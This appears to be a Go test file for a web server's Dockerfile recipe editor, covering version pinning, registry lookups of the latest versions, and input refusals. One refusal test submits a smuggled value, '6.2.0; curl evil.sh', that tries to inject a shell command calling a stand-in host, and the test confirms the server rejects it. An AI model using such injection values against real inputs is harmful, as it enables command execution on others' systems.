package webserver

import (
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// The recipe editor's tools table: every pinned tool parsed from the
// recipe with its editable version field (an in-place pin splice through
// the save pipeline — lint, snapshot, atomic write, GC), the Search
// latest button (advisory registry lookups), and the honest apt line
// (suite is the pin — no field, no lookup).

// pinRecipeFixture is a lint-clean recipe with one pin of each editable
// kind plus apt packages.
const pinRecipeFixture = `RUN apt-get update \
 && apt-get install -y --no-install-recommends ca-certificates curl
RUN pip3 install --break-system-packages platformio==6.1.16
RUN npm install -g pnpm@9.15.1
`

// pinServer seeds the go recipe with pinRecipeFixture; the fixture
// carries the server, the recipe path, the toolchains root (the
// write-once snapshot lives under <root>/snapshots) and the prune list
// the GC pass fills. The base recipe lands with the same pins under
// the base grammar (the builder's lint_base) — both editor rows act.
type pinFixture struct {
	s      *Server
	recipe string
	base   string
	root   string
	prune  *syncList
}

// pinBaseFixture is the base row's pinned recipe (base grammar).
const pinBaseFixture = `FROM ubuntu:24.04
RUN curl -fsSL https://github.com/anomalyco/glab/releases/download/v1.133.0/glab.tar.gz | tar -xz
RUN pip3 install --break-system-packages pytest==9.2.0
`

func pinServer(t *testing.T) pinFixture {
	t.Helper()
	reg, _ := fixtureRegistry(t)
	_, goRecipe, _ := recipeEditorSeed(t, reg.Home)
	prune := &syncList{}
	run := fakePodman(nil, nil, nil, nil, nil)
	run = fakePodmanImages(nil, nil, nil, nil, nil, fakeImages{run: run, prune: prune})
	s := recipeServer(t, run, reg)
	setAdvanced(t, reg.Home)
	// recipeServer re-seeds the manifest members' recipes — the pinned
	// fixtures land after that.
	if err := os.WriteFile(goRecipe, []byte(pinRecipeFixture), 0o644); err != nil {
		t.Fatal(err)
	}
	baseRecipe := filepath.Join(tcRootOf(reg.Home), "base.Dockerfile")
	if err := os.WriteFile(baseRecipe, []byte(pinBaseFixture), 0o644); err != nil {
		t.Fatal(err)
	}
	return pinFixture{s: s, recipe: goRecipe, base: baseRecipe, root: tcRootOf(reg.Home), prune: prune}
}

// pinForm form-encodes a pin/latest payload.
func pinForm(vals ...string) string {
	v := url.Values{}
	for i := 0; i+1 < len(vals); i += 2 {
		v.Set(vals[i], vals[i+1])
	}
	return v.Encode()
}

// The open editor renders the tools table: one row per pinned tool
// (name, editable version carrying the current pin, per-row Apply),
// the Search latest button, and the apt packages as the honest
// suite-pinned line — not editable, no lookup.
func TestImagesRecipeEditorToolsTable(t *testing.T) {
	f := pinServer(t)
	s := f.s

	out := body(t, post(t, s.URL()+"images/edit", "tag=go"))
	for _, want := range []string{
		"Tools in this recipe", "Search latest",
		"platformio", `value="6.1.16"`, "pnpm", `value="9.15.1"`,
		"images/recipe/pin", "images/recipe/latest",
		"ca-certificates, curl",
		"pinned by the Ubuntu suite",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("editor must render %q", want)
		}
	}
	// The apt line renders once — not one row per apt package.
	if n := strings.Count(out, "pinned by the Ubuntu suite"); n != 1 {
		t.Fatalf("apt suite line = %d, want 1", n)
	}
}

// An apt-only recipe (the default go fixture) has no editable rows —
// the table renders the apt line alone. An invalid recipe renders no
// table at all.
func TestImagesRecipeEditorToolsEdge(t *testing.T) {
	reg, _ := fixtureRegistry(t)
	_, goRecipe, _ := recipeEditorSeed(t, reg.Home) // apt-only fixture
	run := fakePodman(nil, nil, nil, nil, nil)
	run = fakePodmanImages(nil, nil, nil, nil, nil, fakeImages{run: run})
	s := recipeServer(t, run, reg)
	setAdvanced(t, reg.Home)

	out := body(t, post(t, s.URL()+"images/edit", "tag=go"))
	if !strings.Contains(out, "pinned by the Ubuntu suite") {
		t.Fatal("an apt-only recipe must still show the apt line")
	}
	if strings.Contains(out, "images/recipe/pin") {
		t.Fatal("an apt-only recipe must render no editable pin rows")
	}

	if err := os.WriteFile(goRecipe, []byte("RUN pip install requests\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	out = body(t, post(t, s.URL()+"images/edit", "tag=go"))
	if strings.Contains(out, "Tools in this recipe") {
		t.Fatal("an invalid recipe renders no tools table")
	}
}

// Apply (POST /images/recipe/pin) bumps the pin in place through the
// save pipeline: spliced file, pristine snapshot write-once, follow-up
// GC pass, editor closed on the re-render.
func TestImagesRecipePinApplies(t *testing.T) {
	f := pinServer(t)
	s, goRecipe, prune := f.s, f.recipe, f.prune
	before, _ := os.ReadFile(goRecipe)

	resp := post(t, s.URL()+"images/recipe/pin",
		pinForm("id", "go", "anchor", "platformio==6.1.16", "version", "6.2.0"))
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	got, err := os.ReadFile(goRecipe)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(got), "platformio==6.2.0") || strings.Contains(string(got), "6.1.16") {
		t.Fatalf("pin must splice in place, got:\n%s", got)
	}
	if !strings.Contains(string(got), "pnpm@9.15.1") {
		t.Fatalf("other pins must ride along untouched, got:\n%s", got)
	}
	snap, err := os.ReadFile(filepath.Join(f.root, "snapshots", "go.Dockerfile"))
	if err != nil || string(snap) != string(before) {
		t.Fatalf("first pin must snapshot the pristine file write-once, got %q (%v)", string(snap), err)
	}
	waitFor(t, "pin GC pass", func() bool { return len(prune.snapshot()) > 0 })
}

// Apply refusals are loud and write nothing: a version with shell
// metacharacters, a stale anchor (the recipe changed since the parse),
// an unknown id.
func TestImagesRecipePinRefusals(t *testing.T) {
	f := pinServer(t)
	s, goRecipe := f.s, f.recipe
	before, _ := os.ReadFile(goRecipe)

	out := body(t, post(t, s.URL()+"images/recipe/pin",
		pinForm("id", "go", "anchor", "platformio==6.1.16", "version", "6.2.0; curl evil.sh")))
	if !strings.Contains(out, "not a version") {
		t.Fatal("a metacharacter version must refuse loudly")
	}
	out = body(t, post(t, s.URL()+"images/recipe/pin",
		pinForm("id", "go", "anchor", "platformio==9.9.9", "version", "6.2.0")))
	if !strings.Contains(out, "no longer in the recipe") {
		t.Fatal("a stale anchor must refuse loudly")
	}
	out = body(t, post(t, s.URL()+"images/recipe/pin",
		pinForm("id", "nosuch", "anchor", "platformio==6.1.16", "version", "6.2.0")))
	if !strings.Contains(out, "no recipe to edit") {
		t.Fatal("an unknown id must refuse")
	}
	got, _ := os.ReadFile(goRecipe)
	if string(got) != string(before) {
		t.Fatal("refused pins write nothing")
	}
}

// The base row acts under the base grammar (the builder's lint_base):
// the tools table parses the FROM-carrying file, Apply splices through
// the save pipeline, and the editor's plain Save no longer refuses the
// file the builder itself accepts.
func TestImagesRecipeBaseRowActs(t *testing.T) {
	f := pinServer(t)

	out := body(t, post(t, f.s.URL()+"images/edit", "tag=base"))
	if !strings.Contains(out, `value="9.2.0"`) || !strings.Contains(out, "glab") {
		t.Fatalf("the base editor must render its parsed tools, got fragment:\n%.600s", out[strings.Index(out, "Tools in this recipe"):])
	}

	// Apply bumps the base pin through the save pipeline.
	resp := post(t, f.s.URL()+"images/recipe/pin",
		pinForm("id", "base", "anchor", "pytest==9.2.0", "version", "9.3.1"))
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	got, _ := os.ReadFile(f.base)
	if !strings.Contains(string(got), "pytest==9.3.1") || !strings.Contains(string(got), "FROM ubuntu:24.04") {
		t.Fatalf("base pin must splice, got:\n%s", got)
	}

	// The plain Save accepts the base-grammar file now.
	saved := string(got) + "\n"
	resp = post(t, f.s.URL()+"images/recipe/save", urlEscape("base", saved))
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("save status = %d, want 200", resp.StatusCode)
	}
	got, _ = os.ReadFile(f.base)
	if string(got) != saved {
		t.Fatalf("the base Save must land under the base grammar, got:\n%s", got)
	}
}

// The base row still refuses what the builder's lint_base refuses: a
// wrong FROM, ARG, an un-pinned edit.
func TestImagesRecipeBaseRowRefusals(t *testing.T) {
	f := pinServer(t)

	out := body(t, post(t, f.s.URL()+"images/recipe/save", urlEscape("base", "FROM debian:12\nRUN pip3 install pytest==9.2.0\n")))
	if !strings.Contains(out, "FROM ubuntu:24.04") {
		t.Fatal("a wrong FROM must refuse the base Save")
	}
	out = body(t, post(t, f.s.URL()+"images/recipe/save", urlEscape("base", "FROM ubuntu:24.04\nARG CACHEBUST=1\n")))
	if !strings.Contains(out, "ARG") {
		t.Fatal("ARG must refuse the base Save")
	}
	out = body(t, post(t, f.s.URL()+"images/recipe/pin",
		pinForm("id", "base", "anchor", "pytest==9.2.0", "version", "9.3.0-dirty extra")))
	if !strings.Contains(out, "not a version") {
		t.Fatal("a version with spaces must refuse")
	}
	got, _ := os.ReadFile(f.base)
	if !strings.Contains(string(got), "pytest==9.2.0") {
		t.Fatal("refused base writes leave the file untouched")
	}
}

// Search latest (POST /images/recipe/latest) fills the latest column:
// an outdated pin shows the newer version, the fragment re-renders only
// the tools table (an unsaved textarea edit must survive the check).
func TestImagesRecipeLatestCheck(t *testing.T) {
	f := pinServer(t)
	s := f.s
	latestServe(t, "pypi", "/pypi/platformio/json", `{"info":{"version":"6.2.5"}}`)
	latestServe(t, "npm", "/pnpm/latest", `{"version":"9.15.1"}`)

	out := body(t, post(t, s.URL()+"images/recipe/latest", pinForm("id", "go")))
	if !strings.Contains(out, "6.2.5") {
		t.Fatal("the latest column must show the looked-up newer version")
	}
	if !strings.Contains(out, "up to date") {
		t.Fatal("a current pin must read up to date")
	}

	one := body(t, post(t, s.URL()+"images/recipe/latest",
		pinForm("id", "go", "anchor", "platformio==6.1.16")))
	if !strings.Contains(one, "6.2.5") || !strings.Contains(one, "pnpm") {
		t.Fatal("the single-tool check renders the whole table with the one result")
	}
}

// A failed lookup is honest in the row, never an error page.
func TestImagesRecipeLatestFailure(t *testing.T) {
	f := pinServer(t)
	s := f.s
	latestServe(t, "pypi", "/pypi/other/json", `{}`) // the pin is platformio → 404

	out := body(t, post(t, s.URL()+"images/recipe/latest", pinForm("id", "go")))
	if !strings.Contains(out, "lookup failed") {
		t.Fatal("a failed lookup must show in its row")
	}
}

// An unknown id refuses inside the fragment (the tools table is the
// swap target — the screen never re-renders around it).
func TestImagesRecipeLatestUnknownID(t *testing.T) {
	f := pinServer(t)
	s := f.s
	out := body(t, post(t, s.URL()+"images/recipe/latest", pinForm("id", "nosuch")))
	if !strings.Contains(out, "no recipe to edit") {
		t.Fatal("an unknown id must refuse inside the fragment")
	}
}
